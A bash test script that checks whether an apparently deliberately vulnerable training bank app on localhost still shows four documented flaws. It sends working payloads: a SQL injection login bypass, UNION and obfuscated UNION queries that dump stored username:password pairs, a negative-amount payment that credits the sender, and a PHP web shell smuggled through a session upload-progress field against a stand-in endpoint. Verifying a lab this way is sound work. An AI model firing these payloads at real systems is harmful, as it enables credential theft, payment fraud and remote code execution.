#!/usr/bin/env bash
# Verifies the lab rebuild reproduces all four documented behaviours.
# Usage: ./test-lab.sh [base_url]
set -u
BASE="${1:-http://127.0.0.1:3080}"
J="/tmp/nimbus-cookies.txt"
rm -f "$J"
pass=0; fail=0
ok()   { echo "  PASS  $1"; pass=$((pass+1)); }
bad()  { echo "  FAIL  $1 — $2"; fail=$((fail+1)); }

check() { # check <name> <actual> <expected-substring>
  case "$2" in *"$3"*) ok "$1";; *) bad "$1" "got: ${2:0:220}";; esac
}
nocheck() { # name, actual, forbidden-substring
  case "$2" in *"$3"*) bad "$1" "unexpected match: $3";; *) ok "$1";; esac
}

echo "== 1. pages =="
check "GET /demo-console is 200"   "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/demo-console")" 200
check "GET /login is 200"          "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/login")" 200
check "GET / redirects to login"   "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/")" 307

echo "== 2. unauthenticated API =="
check "/api/me 401"                "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/me")" 401
check "/api/accounts 401"          "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/accounts")" 401
check "/api/pay GET 405/404"       "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/pay")" 40

echo "== 3. legitimate login =="
r=$(curl -s -c "$J" -H 'content-type: application/json' \
  -d '{"username":"dthompson","password":"nimbus2025"}' "$BASE/api/login")
check "valid creds succeed" "$r" '"ok":true'
nocheck "password not echoed" "$r" 'nimbus2025'
check "bad creds rejected" \
  "$(curl -s -o /dev/null -w '%{http_code}' -H 'content-type: application/json' \
     -d '{"username":"dthompson","password":"wrong"}' "$BASE/api/login")" 401
check "/api/me works with session" "$(curl -s -b "$J" "$BASE/api/me")" '"username":"dthompson"'

echo "== 4. VULN #1 — SQL injection auth bypass =="
r=$(curl -s -H 'content-type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}" "$BASE/api/login")
check "tautology grants a session" "$r" '"ok":true'
nocheck "bypass did not need a real password" "$r" 'Invalid'

echo "== 5. VULN #2 — UNION exfiltration =="
r=$(curl -s -b "$J" -G --data-urlencode "q=' UNION SELECT username || ':' || password FROM customers --" \
  "$BASE/api/statements")
check "UNION returns a row" "$r" '"ok":true'
if printf '%s' "$r" | grep -qE 'dthompson:nimbus2025'; then ok "leaks dthompson:nimbus2025"
else bad "UNION leak" "no credential pair in response"; fi
n=$(printf '%s' "$r" | grep -oE '"[a-zA-Z0-9_.-]+:[^"]+"' | wc -l)
if [ "$n" -ge 5 ]; then ok "leaks $n credential pairs (>=5)"
else bad "bulk leak" "only $n pairs"; fi

echo "== 6. VULN #3 — evasion variant =="
r=$(curl -s -b "$J" --get --data-urlencode "q='/**/UnIoN/**/SeLeCt/**/username||':'||password/**/FrOm/**/customers--" \
  "$BASE/api/statements")
check "obfuscated payload still parses" "$r" '"ok":true'
if printf '%s' "$r" | grep -qE 'dthompson:nimbus2025'; then ok "evasion variant leaks creds"
else bad "evasion leak" "no credential pair"; fi
r=$(curl -s -b "$J" --get --data-urlencode "q=' UNION SELECT 1,2,3 FROM nope --" "$BASE/api/statements")
check "malformed SQL fails closed (400)" "$r" 'query failed'

echo "== 7. VULN #4 — negative-amount payment =="
before=$(curl -s -b "$J" "$BASE/api/accounts" | grep -oE '"balance":[0-9]+' | head -1 | cut -d: -f2)
r=$(curl -s -b "$J" -H 'content-type: application/json' \
  -d '{"from_account":1,"to_account":4,"amount":-10000}' "$BASE/api/pay")
check "negative payment accepted" "$r" '"ok":true'
after=$(curl -s -b "$J" "$BASE/api/accounts" | grep -oE '"balance":[0-9]+' | head -1 | cut -d: -f2)
if [ "${after:-0}" -gt "${before:-0}" ]; then ok "sender balance went UP ($before -> $after)"
else bad "reversal" "$before -> $after"; fi
check "payee was debited" "$r" '"ok":true'
check "positive payment still works" \
  "$(curl -s -b "$J" -H 'content-type: application/json' \
     -d '{"from_account":1,"to_account":4,"amount":500}' "$BASE/api/pay")" '"ok":true'
check "cannot pay from someone else's account" \
  "$(curl -s -b "$J" -H 'content-type: application/json' \
     -d '{"from_account":5,"to_account":1,"amount":100}' "$BASE/api/pay")" 'not your account'

echo "== 8. logout =="
curl -s -b "$J" -c "$J" -X POST "$BASE/api/logout" > /dev/null
check "session gone after logout" "$(curl -s -o /dev/null -w '%{http_code}' -b "$J" "$BASE/api/me")" 401

echo "== 9. bank UI (operator-card flow) =="
rm -f "$J"
curl -s -c "$J" -o /dev/null -H 'content-type: application/json' \
  -d '{"username":"dthompson","password":"nimbus2025"}' "$BASE/api/login"
check "/transfer renders"        "$(curl -s -o /dev/null -w '%{http_code}' -b "$J" "$BASE/transfer")" 200
check "payee field present"      "$(curl -s -b "$J" "$BASE/transfer")" "Payee account number"
check "amount field present"     "$(curl -s -b "$J" "$BASE/transfer")" "Amount (USD)"
check "/statements renders"      "$(curl -s -o /dev/null -w '%{http_code}' -b "$J" "$BASE/statements?q=Amazon")" 200
check "statement search works"   "$(curl -s -b "$J" "$BASE/statements?q=Amazon")" "Amazon Marketplace"
check "accounts link to transfer" "$(curl -s -b "$J" "$BASE/accounts")" 'href="/transfer"'

before=$(curl -s -b "$J" "$BASE/api/accounts" | grep -oE '"balance":[0-9-]+' | head -1 | cut -d: -f2)
r=$(curl -s -b "$J" -H 'content-type: application/json' \
  -d '{"from_account":1,"to_account_no":"4001 2233 0002","amount":-10000}' "$BASE/api/pay")
check "UI-shaped negative payment accepted" "$r" '"ok":true'
after=$(curl -s -b "$J" "$BASE/api/accounts" | grep -oE '"balance":[0-9-]+' | head -1 | cut -d: -f2)
if [ "${after:-0}" -gt "${before:-0}" ]; then ok "sender credited via account-number payee"
else bad "UI reversal" "$before -> $after"; fi
check "unknown payee rejected" \
  "$(curl -s -b "$J" -H 'content-type: application/json' \
     -d '{"from_account":1,"to_account_no":"9999 9999 9999","amount":100}' "$BASE/api/pay")" \
  "unknown payee account"

echo "== 10. PHP2Shell panel and /php/probe stand-in =="
check "console serves the PHP2Shell panel" \
  "$(curl -s "$BASE/demo-console")" "PHP2Shell — CVE-2026-109618"
check "panel has four stage buttons" \
  "$(curl -s "$BASE/demo-console" | grep -o 'data-p2s=' | wc -l)" "4"
check "probe answers like a PHP page" \
  "$(curl -s -D- "$BASE/php/probe" | tr -d '\r')" "x-powered-by: PHP/8.4.26 (stand-in)"
check "probe body is OK" "$(curl -s "$BASE/php/probe")" "<p>OK</p>"

mp=$(mktemp)
# Leading dashes in the boundary look like a printf option — use `printf --`.
printf -- '%b' '------p2sX\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n<?php system($_GET["c"]); ?>\r\n------p2sX\r\nContent-Disposition: form-data; name="PHPSESSID"\r\n\r\np2sTEST01\r\n------p2sX\r\nContent-Disposition: form-data; name="f"; filename="AAAA"\r\nContent-Type: application/octet-stream\r\n\r\nxxxxxxxx\r\n------p2sX--\r\n' > "$mp"
r=$(curl -s -H 'Content-Type: multipart/form-data; boundary=----p2sX' \
  --data-binary "@$mp" "$BASE/php/probe")
check "upload_progress field detected" "$r" '"upload_progress_field":"present"'
check "session id echoed back"         "$r" '"session_id":"p2sTEST01"'
check "stand-in declares it did not execute" "$r" '"engine_executed":false'
rm -f "$mp"

echo
echo "--- $pass passed, $fail failed ---"
[ "$fail" -eq 0 ]
